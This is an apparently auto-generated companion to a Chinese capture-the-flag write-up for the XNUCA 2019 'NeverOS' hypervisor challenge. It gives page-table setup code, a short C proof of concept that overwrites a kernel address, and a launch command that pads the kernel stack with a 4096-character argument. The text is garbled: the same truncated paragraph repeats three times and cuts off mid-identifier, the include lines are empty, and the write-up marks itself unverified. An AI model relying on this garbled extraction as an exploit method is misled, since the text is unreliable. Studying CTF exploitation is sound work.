# NeverOS WP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FAC5D35D4B5F2CA7`
> Repository: NeSE-Team/OurChallenges
> Original path: XNUCA2019Qualifier/Pwn/NeverOS/NeverOS.md
> Source: https://github.com/NeSE-Team/OurChallenges/blob/c7c2c3b5e377fc9f9c9ac5dfefa72630d6b4307f/XNUCA2019Qualifier/Pwn/NeverOS/NeverOS.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** XNUCA 2019 Qualifier
**Difficulty:** 

## Description

1. 在hypervisor的setup_paging函数里，首先安装了这么的页表： define PS_LIMIT (0x200000) define KERNEL_STACK_SIZE (0x4000) define MAX_KERNEL_SIZE (PS_LIMIT - 0x5000 - KERNEL_STACK_SIZE) define MEM_SIZE (PS_LIMIT * 0x10) uint64_t pml4_addr = MAX_KERNEL_SIZE; uint64_t *pml4 = (void*) (vm->mem + pml4_addr); uint64_t pdp_addr = pml4_addr + 0x1000; uint64_t *pdp = (void*) (vm->mem + pdp_addr); uint64_t pd_addr = pdp_addr + 0x1000; uint64_t *pd = (void*) (vm->mem + pd_addr); pml4[0] = PDE64_PRESENT | PDE64_RW | PDE64_USER | pdp_addr; pdp[0] = PDE64_PRESENT | PDE64_RW | PDE64_USER | pd_addr; pd[0] = PDE64_PRESENT | PDE64_RW | PDE64_PS; /* kernel only, no PED64_USER */ sregs.cr3 = pml4_addr; sregs.cr4 = CR4_PAE; PDE_P

## Concept

1. 在hypervisor的setup_paging函数里，首先安装了这么的页表： define PS_LIMIT (0x200000) define KERNEL_STACK_SIZE (0x4000) define MAX_KERNEL_SIZE (PS_LIMIT - 0x5000 - KERNEL_STACK_SIZE) define MEM_SIZE (PS_LIMIT * 0x10) uint64_t pml4_addr = MAX_KERNEL_SIZE; uint64_t *pml4 = (void*) (vm->mem + pml4_addr); uint64_t pdp_addr = pml4_addr + 0x1000; uint64_t *pdp = (void*) (vm->mem + pdp_addr); uint64_t pd_addr = pdp_addr + 0x1000; uint64_t *pd = (void*) (vm->mem + pd_addr); pml4[0] = PDE64_PRESENT | PDE64_RW | PDE64_USER | pdp_addr; pdp[0] = PDE64_PRESENT | PDE64_RW | PDE64_USER | pd_addr; pd[0] = PDE64_PRESENT | PDE64_RW | PDE64_PS; /* kernel only, no PED64_USER */ sregs.cr3 = pml4_addr; sregs.cr4 = CR4_PAE; PDE_P

## Objective

Reproduce the documented solution for NeverOS WP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 漏洞点
- 利用
- 利用 (command 2)

## Tools

python

## Phases

### analysis: 漏洞点

1. 在hypervisor的setup_paging函数里，首先安装了这么的页表： define PS_LIMIT (0x200000) define KERNEL_STACK_SIZE (0x4000) define MAX_KERNEL_SIZE (PS_LIMIT - 0x5000 - KERNEL_STACK_SIZE) define MEM_SIZE (PS_LIMIT * 0x10) uint64_t pml4_addr = MAX_KERNEL_SIZE; uint64_t *pml4 = (void*) (vm->mem + pml4_addr); uint64_t pdp_addr = pml4_addr + 0x1000; uint64_t *pdp = (void*) (vm->mem + pdp_addr); uint64_t pd_addr = pdp_addr + 0x1000; uint64_t *pd = (void*) (vm->mem + pd_addr); pml4[0] = PDE64_PRESENT | PDE64_RW | PDE64_US

```c
/* Maps
 *  0x8000000000 ~ 0x8002000000 -> 0 ~ 0x2000000
 */
void init_pagetable() {
  uint64_t* pml4;
  asm("mov %[pml4], cr3" : [pml4]"=r"(pml4));
  uint64_t* pdp = (uint64_t*) ((uint64_t) pml4 + 0x3000);
  pml4[1] = PDE64_PRESENT | PDE64_RW | (uint64_t) pdp; // 0x8000000000
  uint64_t* pd = (uint64_t*) ((uint64_t) pdp + 0x1000);
  pdp[0] = PDE64_PRESENT | PDE64_RW | (uint64_t) pd;
  for(uint64_t i = 0; i < 0x10; i++)
    pd[i] = PDE64_PRESENT | PDE64_RW | PDE64_PS | (i * KERNEL_PAGING_SIZE);
}
```

### analysis: 利用

然后注意到很关键的一个点，就是pml[0]中的pdp[0]的pd我们是可以有机会修改的，只要我们能把栈往前推一个页面的大小。又因为hypervisor的命令行参数会被压入内核栈中，所以在hypervisor中加入一个页面大小的garbage参数就可以完成前面的利用效果。 POC： 然后启动hypervisor:

```c
#include 
#include 
#include 
#include 
#include 
#include 
#include 

//#define KERNEL_BASE ((char*)0xf740000000)
#define KERNEL_BASE ((char*)0x3b400000)  //hex((0xed0 >> 3)<< 21)
int main() {
  printf("Hello!\n");
  unsigned long edit = (long)KERNEL_BASE;
  char buf[22];
  syscall(0, 0, buf, 1, 0x87,0x87,0x87);
  *(long*)edit = 0xdeadbeef12345679;
  while(1){
    putchar(getchar());
    fflush(stdout);
  }
  return 0;
}
```

### analysis: 利用 (command 2)

然后注意到很关键的一个点，就是pml[0]中的pdp[0]的pd我们是可以有机会修改的，只要我们能把栈往前推一个页面的大小。又因为hypervisor的命令行参数会被压入内核栈中，所以在hypervisor中加入一个页面大小的garbage参数就可以完成前面的利用效果。 POC： 然后启动hypervisor:

```c
./hypervisor.elf kernel.bin ld.so ./user.elf `python -c 'print "a"*4096'`
```

## Source

- Repository: `NeSE-Team/OurChallenges`
- Path: `XNUCA2019Qualifier/Pwn/NeverOS/NeverOS.md`
- Commit: `c7c2c3b5e377fc9f9c9ac5dfefa72630d6b4307f`
- URL: https://github.com/NeSE-Team/OurChallenges/blob/c7c2c3b5e377fc9f9c9ac5dfefa72630d6b4307f/XNUCA2019Qualifier/Pwn/NeverOS/NeverOS.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
